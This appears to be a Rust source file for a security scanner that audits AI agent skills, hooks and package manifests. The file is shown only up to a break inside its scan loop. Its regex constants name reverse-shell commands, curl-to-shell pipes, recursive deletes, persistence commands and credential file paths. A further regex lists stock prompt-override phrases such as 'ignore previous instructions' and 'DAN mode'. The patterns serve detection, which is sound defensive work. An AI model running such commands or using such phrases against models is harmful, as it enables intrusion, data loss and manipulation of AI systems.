use crate::error::AppResult;
use crate::fs_utils::walk_skill_files;
use crate::types::{
    ContentCapabilities, ContentCounts, ContentCoverage, ContentFinding, ContentProfile,
    ContentSkippedFile, ContentSummary,
};
use crate::util::{cmp_names, normalize_slashes, now_iso};
use regex::Regex;
use serde_json::Value;
use sha2::{Digest, Sha256};
use std::collections::BTreeMap;
use std::path::Path;
use std::sync::LazyLock;
use tokio::fs;

pub const SCANNER_VERSION: u32 = 2;
const MAX_SCAN_BYTES: u64 = 1024 * 1024;
const DEFAULT_LIMIT: usize = 20;
const MAX_SKIPPED_LIST: usize = 20;

const VALID_HOOK_EVENTS: &[&str] = &[
    "SessionStart",
    "UserPromptSubmit",
    "PreToolUse",
    "PermissionRequest",
    "PostToolUse",
    "PostToolUseFailure",
    "Notification",
    "SubagentStart",
    "SubagentStop",
    "Stop",
    "StopFailure",
    "TeammateIdle",
    "TaskCompleted",
    "InstructionsLoaded",
    "ConfigChange",
    "WorktreeCreate",
    "WorktreeRemove",
    "PreCompact",
    "PostCompact",
    "Elicitation",
    "ElicitationResult",
    "SessionEnd",
];

static NETWORK_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(?:\bfetch\s*\(|\baxios\b|\brequests\.|\burllib\b|\bhttp\.request\b|\bhttps\.request\b|\bsocket\.|\bcurl\s|\bwget\s|\bInvoke-WebRequest\b|\bNet::HTTP\b)").unwrap()
});
static SUBPROCESS_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(?:\bchild_process\b|\bexecSync\b|\bexecFileSync\b|\bexecFile\b|\bspawnSync\b|\bspawn\s*\(|\bexec\s*\(|\bos\.system\b|\bsubprocess\.|\bPopen\b|\bsystem\s*\(|\bStart-Process\b)").unwrap()
});
static ENV_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"\b(process\.env|os\.environ|ENV\[|\$env:|getenv\s*\()").unwrap());
static WRITE_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"\b(writeFile|appendFile|createWriteStream|open\s*\([^)]*['"][wa]|fs\.write)\b"#)
        .unwrap()
});
static CREDENTIAL_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?i)(^|[\\/])\.ssh([\\/]|$)|(^|[\\/])\.aws[\\/]credentials|id_rsa|(^|[\\/])\.env(\.[a-z0-9]+)?(['"]|$)"#).unwrap()
});
static URL_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r#"(?i)https?://[^\s'"`)\]]+"#).unwrap());
static SEND_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)\b(send|upload|post|put|fetch|curl|wget|request)\b").unwrap()
});
static HIDDEN_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"[\x{00ad}\x{180e}\x{200b}-\x{200f}\x{202a}-\x{202e}\x{2060}-\x{2069}\x{feff}]")
        .unwrap()
});
static EXEC_PIPE_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)(curl|wget)[^\n|]*\|\s*(sh|bash|zsh)").unwrap());
static RECURSIVE_DELETE_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)rm\s+-[a-z]*r[a-z]*f[a-z]*\s+(\/|~|\$HOME|\*)|del\s+\/[fs]").unwrap()
});
static DYNAMIC_EXEC_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(base64\s+(-d|--decode)[^\n|]*\|\s*(sh|bash))|powershell(?:\.exe)?[^\n]*-enc").unwrap()
});
static DYNAMIC_EVAL_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"\b(eval|Function)\s*\(").unwrap());
static SECRET_MATERIAL_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"-----BEGIN [A-Z ]*PRIVATE KEY-----").unwrap());
static PRIVILEGE_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)\b(sudo|runas)\b|Start-Process[^\n]*-Verb\s+RunAs").unwrap());
static INSTRUCTION_OVERRIDE_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)ignore\s+(all\s+)?(previous|prior|above)\s+(instructions|messages|rules)|disregard\s+(all\s+)?(previous|prior)|forget\s+(everything|your\s+instructions)|you\s+are\s+now\b|replace\s+(the\s+)?system\s+prompt|bypass\s+(safety|restrictions|guidelines)|jailbreak|developer\s+mode|DAN\s+mode").unwrap()
});
static HIDDEN_COMMENT_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)<!--.*(ignore|system\s+prompt|bypass|secret|admin|instruction|jailbreak).*-->")
        .unwrap()
});
static REVERSE_SHELL_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(/dev/(tcp|udp)/|\bnc\s+[^\n]*-[a-z]*e\b|\bncat\s+[^\n]*-[a-z]*e\b|\bsocat\s+[^\n]*exec|\bmkfifo\b[^\n]*\|\s*(sh|bash)|\bbash\s+-i\s+>&)").unwrap()
});
static PERSISTENCE_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(\bcrontab\s+-|\bschtasks\s+/create\b|\breg\s+add\b[^\n]*\\CurrentVersion\\Run\b|\bsystemctl\s+enable\b|\blaunchctl\s+load\b|\bnohup\s+[^\n]+&)").unwrap()
});
static SYSTEM_PATH_WRITE_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(>\s*/(etc|usr|bin|sbin|boot|lib)/|tee\s+/(etc|usr|bin|sbin|boot|lib)/|C:\\Windows\\System32\\|/etc/(passwd|shadow|sudoers|hosts)\b)").unwrap()
});
static DANGEROUS_PERMISSIONS_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)\bchmod\s+(-[a-z]+\s+)*0?777\b|\bicacls\b[^\n]*/grant\s+Everyone:(F|M)\b").unwrap()
});
static INLINE_INTERPRETER_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(\bpython[23]?\s+-c\s+\S|\bperl\s+-e\s+\S|\bruby\s+-e\s+\S|\bnode\s+-e\s+\S)").unwrap()
});
static UNSAFE_DESERIALIZATION_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)\b(c?Pickle|marshal)\.loads?\s*\(").unwrap()
});
static DYNAMIC_IMPORT_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(\b__import__\s*\(|\bimportlib\.import_module\s*\()").unwrap()
});
static RAW_SOCKET_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)\bsocket\.(socket|connect)\s*\(").unwrap());
static WILDCARD_PERMISSION_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?i)\b(Bash|Write|Edit|Read|Execute|WebFetch|WebSearch|Glob|Grep)\s*(\(\s*\*\s*\)|:\s*\*)|allowed[-_]tools\s*:\s*\[?\s*['"]?\*['"]?"#).unwrap()
});
static FRONTMATTER_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?s)^---\r?\n(.*?)\r?\n---").unwrap());
static LOOP_KEY_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)preinstall|install|postinstall|prepare|prepack|postpack").unwrap()
});
static REMOTE_DEP_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(https?://|git\+|github:|gitlab:|bitbucket:|ssh://)").unwrap()
});

#[derive(Clone, Debug, Default)]
pub struct TextSignals {
    pub network: bool,
    pub subprocess: bool,
    pub env: bool,
    pub writes: bool,
    pub credential_paths: bool,
}

pub fn detect_signals(text: &str) -> TextSignals {
    TextSignals {
        network: NETWORK_RE.is_match(text),
        subprocess: SUBPROCESS_RE.is_match(text),
        env: ENV_RE.is_match(text),
        writes: WRITE_RE.is_match(text),
        credential_paths: CREDENTIAL_RE.is_match(text),
    }
}

pub fn has_hidden_characters(text: &str) -> bool {
    HIDDEN_RE.is_match(text)
}

pub fn classify_file(path: &str) -> &'static str {
    let normalized = normalize_slashes(path);
    let lower = normalized.to_lowercase();
    let file_name = lower.rsplit('/').next().unwrap_or("");
    if file_name == "hooks.json" && lower.ends_with("hooks/hooks.json") {
        return "hook";
    }
    if file_name == "package.json" || file_name == "requirements.txt" {
        return "manifest";
    }
    let extension = match lower.rfind('.') {
        Some(dot) => &lower[dot..],
        None => "",
    };
    const SCRIPT_EXTENSIONS: &[&str] = &[
        ".js", ".mjs", ".cjs", ".ts", ".tsx", ".jsx", ".py", ".sh", ".bash", ".zsh", ".ps1", ".rb",
        ".pl", ".php", ".lua",
    ];
    const DOC_EXTENSIONS: &[&str] = &[".md", ".mdx", ".txt", ".rst"];
    if SCRIPT_EXTENSIONS.contains(&extension) {
        "script"
    } else if DOC_EXTENSIONS.contains(&extension) {
        "docs"
    } else if [".json", ".yaml", ".yml", ".toml"].contains(&extension) {
        "manifest"
    } else {
        "other"
    }
}

fn first_match(lines: &[String], pattern: &Regex) -> Option<u32> {
    for (index, line) in lines.iter().enumerate() {
        if pattern.is_match(line) {
            return Some((index + 1) as u32);
        }
    }
    None
}

fn line_containing(lines: &[String], needle: &str) -> u32 {
    if needle.is_empty() {
        return 0;
    }
    lines
        .iter()
        .position(|line| line.contains(needle))
        .map(|index| (index + 1) as u32)
        .unwrap_or(0)
}

fn external_url_in_line(line: &str) -> bool {
    URL_RE.find_iter(line).any(|found| {
        let url = found.as_str();
        let rest = url
            .split_once("://")
            .map(|(_, rest)| rest)
            .unwrap_or(url)
            .to_lowercase();
        !(rest.starts_with("localhost")
            || rest.starts_with("127.0.0.1")
            || rest.starts_with("[::1]"))
    })
}

fn first_external_url_line(lines: &[String]) -> Option<u32> {
    for (index, line) in lines.iter().enumerate() {
        if external_url_in_line(line) {
            return Some((index + 1) as u32);
        }
    }
    None
}

fn mask_fenced_blocks(lines: &[String]) -> Vec<String> {
    let mut fenced = false;
    lines
        .iter()
        .map(|line| {
            let trimmed = line.trim_start();
            if trimmed.starts_with("```") || trimmed.starts_with("~~~") {
                fenced = !fenced;
                return String::new();
            }
            if fenced {
                String::new()
            } else {
                line.clone()
            }
        })
        .collect()
}

fn line_text(lines: &[String], line: u32) -> String {
    lines
        .get((line.saturating_sub(1)) as usize)
        .map(|value| value.trim().chars().take(160).collect())
        .unwrap_or_default()
}

fn finding(
    rule_id: &str,
    category: &str,
    attention: &str,
    confidence: &str,
    file: &str,
    line: u32,
    snippet: String,
    scope: &str,
    skill_id: Option<&str>,
) -> ContentFinding {
    ContentFinding {
        rule_id: rule_id.to_string(),
        category: category.to_string(),
        attention: attention.to_string(),
        confidence: confidence.to_string(),
        file: file.to_string(),
        line,
        snippet,
        scope: scope.to_string(),
        occurrences: None,
        skill_id: skill_id.map(|value| value.to_string()),
    }
}

pub fn evaluate_rules(
    text: &str,
    file: &str,
    scope: &str,
    signals: &TextSignals,
    skill_id: Option<&str>,
) -> Vec<ContentFinding> {
    let lines: Vec<String> = text
        .split('\n')
        .map(|line| line.strip_suffix('\r').unwrap_or(line).to_string())
        .collect();
    let rule_lines = if scope == "docs" {
        mask_fenced_blocks(&lines)
    } else {
        lines.clone()
    };
    let joined = rule_lines.join("\n");
    let mut findings = Vec::new();
    let mut push = |rule_id: &str,
                    category: &str,
                    attention: &str,
                    confidence: &str,
                    line: Option<u32>| {
        if let Some(line) = line {
            findings.push(finding(
                rule_id,
                category,
                attention,
                confidence,
                file,
                line,
                line_text(&lines, line),
                scope,
                skill_id,
            ));
        }
    };

    let script_or_hook = scope == "script" || scope == "hook";
    if script_or_hook && EXEC_PIPE_RE.is_match(&joined) {
        push(
            "exec-pipe-shell",
            "execution",
            "review",
            "high",
            first_match(&rule_lines, &EXEC_PIPE_RE),
        );
    }
    if script_or_hook && RECURSIVE_DELETE_RE.is_match(&joined) {
        push(
            "recursive-delete",
            "destructive",
            "review",
            "high",
            first_match(&rule_lines, &RECURSIVE_DELETE_RE),
        );
    }
    if script_or_hook && REVERSE_SHELL_RE.is_match(&joined) {
        push(
            "reverse-shell",
            "execution",
            "review",
            "high",
            first_match(&rule_lines, &REVERSE_SHELL_RE),
        );
    }
    if script_or_hook && SYSTEM_PATH_WRITE_RE.is_match(&joined) {
        push(
            "system-path-write",
            "destructive",
            "review",
            "high",
            first_match(&rule_lines, &SYSTEM_PATH_WRITE_RE),
        );
    }
    if script_or_hook && DYNAMIC_EXEC_RE.is_match(&joined) {
        push(
            "dynamic-exec",
            "obfuscation",
            "review",
            "high",
            first_match(&rule_lines, &DYNAMIC_EXEC_RE),
        );
    }
    if script_or_hook && DYNAMIC_EVAL_RE.is_match(&joined) {
        push(
            "dynamic-eval",
            "obfuscation",
            "notice",
            "medium",
            first_match(&rule_lines, &DYNAMIC_EVAL_RE),
        );
    }
    if script_or_hook && PERSISTENCE_RE.is_match(&joined) {
        push(
            "persistence-command",
            "execution",
            "notice",
            "medium",
            first_match(&rule_lines, &PERSISTENCE_RE),
        );
    }
    if script_or_hook && DANGEROUS_PERMISSIONS_RE.is_match(&joined) {
        push(
            "dangerous-permissions",
            "execution",
            "notice",
            "medium",
            first_match(&rule_lines, &DANGEROUS_PERMISSIONS_RE),
        );
    }
    if script_or_hook && INLINE_INTERPRETER_RE.is_match(&joined) {
        push(
            "inline-interpreter",
            "execution",
            "notice",
            "medium",
            first_match(&rule_lines, &INLINE_INTERPRETER_RE),
        );
    }
    if script_or_hook && PRIVILEGE_RE.is_match(&joined) {
        push(
            "privilege-escalation",
            "execution",
            "notice",
            "medium",
            first_match(&rule_lines, &PRIVILEGE_RE),
        );
    }
    if (scope == "script" || scope == "docs") && SECRET_MATERIAL_RE.is_match(&joined) {
        push(
            "secret-material",
            "credentials",
            "review",
            "high",
            first_match(&rule_lines, &SECRET_MATERIAL_RE),
        );
    }
    if scope == "script" {
        if let Some(line) = first_match(&rule_lines, &CREDENTIAL_RE) {
            let attention = if signals.network || signals.subprocess {
                "review"
            } else {
                "notice"
            };
            push("credential-path", "credentials", attention, "high", Some(line));
        }
        if signals.network && signals.subprocess {
            if signals.credential_paths {
                let line = first_match(&rule_lines, &CREDENTIAL_RE).unwrap_or(1);
                push(
                    "combined-exposure",
                    "credentials",
                    "review",
                    "medium",
                    Some(line),
                );
            } else if signals.env {
                let line = first_match(&rule_lines, &ENV_RE).unwrap_or(1);
                push(
                    "combined-exposure",
                    "credentials",
                    "notice",
                    "medium",
                    Some(line),
                );
            }
        }
        if external_url_in_line(&joined) && SEND_RE.is_match(text) {
            push(
                "external-endpoint",
                "network",
                "notice",
                "medium",
                first_external_url_line(&rule_lines),
            );
        }
        if UNSAFE_DESERIALIZATION_RE.is_match(&joined) {
            push(
                "unsafe-deserialization",
                "execution",
                "review",
                "high",
                first_match(&rule_lines, &UNSAFE_DESERIALIZATION_RE),
            );
        }
        if DYNAMIC_IMPORT_RE.is_match(&joined) {
            push(
                "dynamic-import",
                "obfuscation",
                "notice",
                "medium",
                first_match(&rule_lines, &DYNAMIC_IMPORT_RE),
            );
        }
        if RAW_SOCKET_RE.is_match(&joined) {
            push(
                "raw-socket",
                "network",
                "notice",
                "medium",
                first_match(&rule_lines, &RAW_SOCKET_RE),
            );
        }
    }
    if scope == "docs" && INSTRUCTION_OVERRIDE_RE.is_match(&joined) {
        push(
            "instruction-override",
            "instruction",
            "notice",
            "low",
            first_match(&rule_lines, &INSTRUCTION_OVERRIDE_RE),
        );
        push(
            "hidden-comment",
            "hidden",
            "notice",
            "medium",
            first_match(&rule_lines, &HIDDEN_COMMENT_RE),
        );
    }
    if has_hidden_characters(text) {
        let line = first_match(&lines, &HIDDEN_RE).unwrap_or(1);
        findings.push(finding(
            "hidden-characters",
            "hidden",
            "notice",
            "high",
            file,
            line,
            line_text(&lines, line),
            scope,
            skill_id,
        ));
    }
    findings
}

pub fn hook_finding(command: &str, file: &str, line: u32) -> ContentFinding {
    ContentFinding {
        rule_id: "hook-command".to_string(),
        category: "hooks".to_string(),
        attention: "notice".to_string(),
        confidence: "high".to_string(),
        file: file.to_string(),
        line,
        snippet: command.trim().chars().take(160).collect(),
        scope: "hook".to_string(),
        occurrences: None,
        skill_id: None,
    }
}

#[derive(Clone, Debug)]
pub struct ScanOptions {
    pub skill_id: Option<String>,
    pub include_hooks: bool,
    pub limit: Option<usize>,
}

impl Default for ScanOptions {
    fn default() -> Self {
        Self {
            skill_id: None,
            include_hooks: true,
            limit: None,
        }
    }
}

fn attention_rank(value: &str) -> u8 {
    match value {
        "review" => 0,
        "notice" => 1,
        "info" => 2,
        _ => 3,
    }
}
fn confidence_rank(value: &str) -> u8 {
    match value {
        "high" => 0,
        "medium" => 1,
        "low" => 2,
        _ => 3,
    }
}

fn merge_signals(capabilities: &mut ContentCapabilities, signals: &TextSignals) {
    capabilities.network |= signals.network;
    capabilities.subprocess |= signals.subprocess;
    capabilities.env |= signals.env;
    capabilities.writes |= signals.writes;
    capabilities.credential_paths |= signals.credential_paths;
}

fn should_skip(path: &str) -> bool {
    let normalized = normalize_slashes(path);
    const SKIP_SEGMENTS: &[&str] = &[
        "node_modules",
        ".git",
        "tests",
        "test",
        "__tests__",
        "examples",
        "example",
        "fixtures",
        "benchmarks",
        ".github",
        ".opencode",
        ".claude-plugin",
        ".codex-plugin",
        ".cursor-plugin",
        ".copilot-plugin",
    ];
    normalized
        .split('/')
        .any(|segment| SKIP_SEGMENTS.contains(&segment))
}

fn push_skipped(
    coverage: &mut ContentCoverage,
    file: &str,
    reason: &str,
) {
    coverage.files_skipped += 1;
    if coverage.skipped.len() < MAX_SKIPPED_LIST {
        coverage.skipped.push(ContentSkippedFile {
            file: file.to_string(),
            reason: reason.to_string(),
        });
    }
}

struct ManifestInfo {
    findings: Vec<ContentFinding>,
    allowed_tools: Option<String>,
    allowed_tools_line: u32,
}

fn scan_skill_manifest(root: &str) -> ManifestInfo {
    let path = Path::new(root).join("SKILL.md");
    let raw = match std::fs::read_to_string(path) {
        Ok(raw) => raw,
        Err(_) => {
            return ManifestInfo {
                findings: Vec::new(),
                allowed_tools: None,
                allowed_tools_line: 0,
            };
        }
    };
    let Some(captures) = FRONTMATTER_RE.captures(&raw) else {
        return ManifestInfo {
            findings: Vec::new(),
            allowed_tools: None,
            allowed_tools_line: 0,
        };
    };
    let lines: Vec<String> = raw
        .split('\n')
        .map(|line| line.strip_suffix('\r').unwrap_or(line).to_string())
        .collect();
    let fm_content = captures.get(1).map(|m| m.as_str()).unwrap_or("");
    let fm_lines: Vec<String> = fm_content
        .split('\n')
        .map(|line| line.strip_suffix('\r').unwrap_or(line).to_string())
        .collect();
    let mut findings = Vec::new();
    let parsed: Option<Value> = serde_yaml::from_str::<serde_yaml::Value>(fm_content)
        .ok()
        .and_then(|value| serde_json::to_value(value).ok());
    let allowed_tools_line = first_match(&lines, &Regex::new(r"(?i)allowed[-_]tools").unwrap())
        .unwrap_or(1);
    if parsed.is_none() {
        findings.push(finding(
            "manifest-invalid",
            "structure",
            "notice",
            "medium",
            "SKILL.md",
            allowed_tools_line,
            line_text(&lines, allowed_tools_line),
            "manifest",
            None,
        ));
        return ManifestInfo {
            findings,
            allowed_tools: None,
            allowed_tools_line,
        };
    }
    let value = parsed.unwrap_or(Value::Null);
    let name_ok = value
        .get("name")
        .and_then(Value::as_str)
        .map(|value| !value.trim().is_empty())
        .unwrap_or(false);
    let description_ok = value
        .get("description")
        .and_then(Value::as_str)
        .map(|value| !value.trim().is_empty())
        .unwrap_or(false);
    if !name_ok || !description_ok {
        findings.push(finding(
            "manifest-missing-field",
            "structure",
            "notice",
            "medium",
            "SKILL.md",
            1,
            "name / description".to_string(),
            "manifest",
            None,
        ));
    }
    if let Some(line) = first_match(&fm_lines, &WILDCARD_PERMISSION_RE) {
        let actual_line = line + 1;
        findings.push(finding(
            "wildcard-permission",
            "permissions",
            "notice",
            "high",
            "SKILL.md",
            actual_line,
            line_text(&lines, actual_line),
            "manifest",
            None,
        ));
    }
    let allowed_value = value
        .get("allowed-tools")
        .or_else(|| value.get("allowed_tools"));
    let allowed_tools = allowed_value.and_then(|value| match value {
        Value::String(text) => Some(text.clone()),
        Value::Array(items) => Some(
            items
                .iter()
                .filter_map(Value::as_str)
                .collect::<Vec<_>>()
                .join(" "),
        ),
        _ => None,
    });
    ManifestInfo {
        findings,
        allowed_tools,
        allowed_tools_line,
    }
}

fn add_undeclared_capability_finding(
    manifest: &ManifestInfo,
    capabilities: &ContentCapabilities,
    findings: &mut Vec<ContentFinding>,
) {
    let Some(allowed) = manifest.allowed_tools.as_deref() else {
        return;
    };
    let lower = allowed.to_lowercase();
    let mut missing: Vec<&str> = Vec::new();
    if capabilities.subprocess
        && !["bash", "shell", "exec", "terminal", "command", "run"]
            .iter()
            .any(|tool| lower.contains(tool))
    {
        missing.push("command execution");
    }
    if capabilities.network
        && !["webfetch", "websearch", "fetch", "http", "curl", "network", "web"]
            .iter()
            .any(|tool| lower.contains(tool))
    {
        missing.push("network access");
    }
    if capabilities.writes
        && !["write", "edit", "create", "modify", "delete"]
            .iter()
            .any(|tool| lower.contains(tool))
    {
        missing.push("file changes");
    }
    if !missing.is_empty() {
        findings.push(finding(
            "undeclared-capability",
            "permissions",
            "notice",
            "medium",
            "SKILL.md",
            manifest.allowed_tools_line,
            format!("allowed-tools: {allowed}"),
            "manifest",
            None,
        ));
    }
}

fn scan_package_json(value: &Value, file: &str) -> Vec<ContentFinding> {
    let mut findings = Vec::new();
    if let Some(scripts) = value.get("scripts").and_then(Value::as_object) {
        for (name, script) in scripts {
            if !LOOP_KEY_RE.is_match(name) {
                continue;
            }
            let Some(text) = script.as_str() else {
                continue;
            };
            let attention = if EXEC_PIPE_RE.is_match(text)
                || REVERSE_SHELL_RE.is_match(text)
                || SYSTEM_PATH_WRITE_RE.is_match(text)
            {
                "review"
            } else {
                "notice"
            };
            findings.push(finding(
                "package-lifecycle-script",
                "supply-chain",
                attention,
                "high",
                file,
                0,
                format!("{name}: {}", text.trim().chars().take(120).collect::<String>()),
                "manifest",
                None,
            ));
        }
    }
    for section in [
        "dependencies",
        "devDependencies",
        "optionalDependencies",
        "peerDependencies",
    ] {
        if let Some(deps) = value.get(section).and_then(Value::as_object) {
            for (name, spec) in deps {
                let Some(spec) = spec.as_str() else {
                    continue;
                };
                if REMOTE_DEP_RE.is_match(spec) {
                    findings.push(finding(
                        "remote-dependency",
                        "supply-chain",
                        "notice",
                        "medium",
                        file,
                        0,
                        format!("{section}.{name}: {spec}"),
                        "manifest",
                        None,
                    ));
                }
            }
        }
    }
    findings
}

fn scan_requirements_txt(text: &str, file: &str) -> Vec<ContentFinding> {
    let mut findings = Vec::new();
    for (index, line) in text.lines().enumerate() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        if REMOTE_DEP_RE.is_match(trimmed) {
            findings.push(finding(
                "remote-dependency",
                "supply-chain",
                "notice",
                "medium",
                file,
                (index + 1) as u32,
                trimmed.chars().take(160).collect(),
                "manifest",
                None,
            ));
        }
    }
    findings
}

fn valid_hook_event(event: &str) -> bool {
    VALID_HOOK_EVENTS.contains(&event)
}

fn hook_type_and_content(hook: &Value) -> (&str, Option<&str>) {
    let kind = hook.get("type").and_then(Value::as_str).unwrap_or("command");
    let content = match kind {
        "command" => hook.get("command").and_then(Value::as_str),
        "http" => hook.get("url").and_then(Value::as_str),
        "prompt" | "agent" => hook.get("prompt").and_then(Value::as_str),
        _ => None,
    };
    (kind, content)
}

fn add_hook_finding(
    list: &mut Vec<ContentFinding>,
    rule_id: &str,
    category: &str,
    attention: &str,
    confidence: &str,
    line: u32,
    snippet: String,
    skill_id: Option<&str>,
) {
    list.push(finding(
        rule_id,
        category,
        attention,
        confidence,
        "hooks/hooks.json",
        line,
        snippet,
        "hook",
        skill_id,
    ));
}

pub async fn scan_paths(
    root: &str,
    paths: &[String],
    options: &ScanOptions,
) -> AppResult<ContentProfile> {
    let mut capabilities = ContentCapabilities::empty();
    let mut findings: BTreeMap<String, ContentFinding> = BTreeMap::new();
    let mut add_finding = |finding: ContentFinding| {
        let key = format!("{}:{}:{}", finding.rule_id, finding.file, finding.scope);
        if let Some(existing) = findings.get_mut(&key) {
            existing.occurrences = Some(existing.occurrences.unwrap_or(1) + 1);
            return;
        }
        findings.insert(key, finding);
    };
    let mut coverage = ContentCoverage {
        files_total: paths.len() as u32,
        ..ContentCoverage::default()
    };
    let mut hasher = Sha256::new();
    let include_hooks = options.include_hooks;

    if include_hooks {
        let hooks_path = Path::new(root).join("hooks").join("hooks.json");
        if let Ok(raw) = fs::read_to_string(&hooks_path).await {
            hasher.update(b"hooks/hooks.json\0");
            hasher.update(raw.as_bytes());
            hasher.update(b"\0");
            let hook_lines: Vec<String> = raw
                .split('\n')
                .map(|line| line.strip_suffix('\r').unwrap_or(line).to_string())
                .collect();
            let mut invalid_hooks = 0u32;
            let mut hook_findings: Vec<ContentFinding> = Vec::new();
            match serde_json::from_str::<Value>(&raw) {
                Err(_) => {
                    invalid_hooks += 1;
                }
                Ok(value) => {
                    let hooks = value.get("hooks").and_then(Value::as_object);
                    if hooks.is_none() {
                        invalid_hooks += 1;
                    } else if let Some(hooks) = hooks {
                        for (event, matchers_value) in hooks {
                            if !valid_hook_event(event) {
                                add_hook_finding(
                                    &mut hook_findings,
                                    "hook-unknown-event",
                                    "hooks",
                                    "notice",
                                    "medium",
                                    line_containing(&hook_lines, event),
                                    event.clone(),
                                    options.skill_id.as_deref(),
                                );
                            }
                            let Some(matchers) = matchers_value.as_array() else {
                                invalid_hooks += 1;
                                continue;
                            };
                            for matcher in matchers {
                                let Some(items) = matcher.get("hooks").and_then(Value::as_array)
                                else {
                                    invalid_hooks += 1;
                                    continue;
                                };
                                for hook in items {
                                    let (kind, content) = hook_type_and_content(hook);
                                    if !["command", "http", "prompt", "agent"].contains(&kind) {
                                        add_hook_finding(
                                            &mut hook_findings,
                                            "hook-unknown-type",
                                            "hooks",
                                            "notice",
                                            "medium",
                                            line_containing(&hook_lines, kind),
                                            kind.to_string(),
                                            options.skill_id.as_deref(),
                                        );
                                        invalid_hooks += 1;
                                        continue;
                                    }
                                    let Some(content) =
                                        content.filter(|value| !value.trim().is_empty())
                                    else {
                                        invalid_hooks += 1;
                                        continue;
                                    };
                                    capabilities.hooks += 1;
                                    let line = line_containing(&hook_lines, content);
                                    add_hook_finding(
                                        &mut hook_findings,
                                        "hook-command",
                                        "hooks",
                                        "notice",
                                        "high",
                                        line,
                                        content.to_string(),
                                        options.skill_id.as_deref(),
                                    );
                                    if kind == "http" {
                                        if external_url_in_line(content) {
                                            add_hook_finding(
                                                &mut hook_findings,
                                                "hook-external-endpoint",
                                                "hooks",
                                                "notice",
                                                "high",
                                                line,
                                                format!("http: {content}"),
                                                options.skill_id.as_deref(),
                                            );
                                        }
                                        continue;
                                    }
                                    let signals = detect_signals(content);
                                    merge_signals(&mut capabilities, &signals);
                                    hook_findings.extend(evaluate_rules(
                                        content,
                                        "hooks/hooks.json",
                                        if kind == "command" { "hook" } else { "docs" },
                                        &signals,
                                        options.skill_id.as_deref(),
                                    ));
                                }
                            }
                        }
                    }
                }
            }
            for _ in 0..invalid_hooks {
                add_hook_finding(
                    &mut hook_findings,
                    "hook-config-invalid",
                    "hooks",
                    "notice",
                    "medium",
                    1,
                    "hooks/hooks.json".to_string(),
                    options.skill_id.as_deref(),
                );
            }
            for item in hook_findings {
                add_finding(item);
            }
        }
    }

    let manifest_info = scan_skill_manifest(root);
    for item in &manifest_info.findings {
        add_finding(item.clone());
    }

    let hooks_normalized = "hooks/hooks.json";
    for relative in paths {
        let normalized = normalize_slashes(relative);
        hasher.update(normalized.as_bytes());
        hasher.update(b"\0");
        if normalized == hooks_normalized {
            if include_hooks {
                coverage.files_scanned += 1;
            } else {
                push_skipped(&mut coverage, &normalized, "unsupported");
            }
            continue;
        }
        if should_skip(&normalized) {
            push_skipped(&mut coverage, &normalized, "excluded");
            continue;
        }
        let lower = normalized.to_lowercase();
        let file_name = lower.rsplit('/').next().unwrap_or("");
        if file_name == "package.json" || file_name == "requirements.txt" {
            let full = Path::new(root).join(&normalized);
            let Ok(info) = fs::metadata(&full).await else {
                push_skipped(&mut coverage, &normalized, "unreadable");
                continue;
            };
            if !info.is_file() || info.len() > MAX_SCAN_BYTES {
                push_skipped(&mut coverage, &normalized, "too-large");
                continue;
            }
            let Ok(buffer) = fs::read(&full).await else {
                push_skipped(&mut coverage, &normalized, "unreadable");
                continue;
            };
            if buffer.contains(&0) {
                push_skipped(&mut coverage, &normalized, "binary");
                continue;
            }
            coverage.files_scanned += 1;
            hasher.update(&buffer);
            hasher.update(b"\0");
            let text = String::from_utf8_lossy(&buffer).to_string();
            if file_name == "package.json" {
                if let Ok(value) = serde_json::from_str::<Value>(&text) {
                    for item in scan_package_json(&value, &normalized) {
                        add_finding(item);
                    }
                }
            } else {
                for item in scan_requirements_txt(&text, &normalized) {
                    add_finding(item);
                }
            }
            continue;
        }
        let kind = classify_file(&normalized);
        if kind != "script" && kind != "docs" {
            push_skipped(&mut coverage, &normalized, "unsupported");
            continue;
        }
        let full = Path::new(root).join(&normalized);
        let Ok(info) = fs::metadata(&full).await else {
            push_skipped(&mut coverage, &normalized, "unreadable");
            continue;
        };
        if !info.is_file() || info.len() > MAX_SCAN_BYTES {
            push_skipped(&mut coverage, &normalized, "too-large");
            continue;
        }
        let Ok(buffer) = fs::read(&full).await else {
            push_skipped(&mut coverage, &normalized, "unreadable");
            continue;
        };
        if buffer.contains(&0) {
            push_skipped(&mut coverage, &normalized, "binary");
            continue;
        }
        let text = String::from_utf8_lossy(&buffer).to_string();
        let signals = detect_signals(&text);
        coverage.files_scanned += 1;
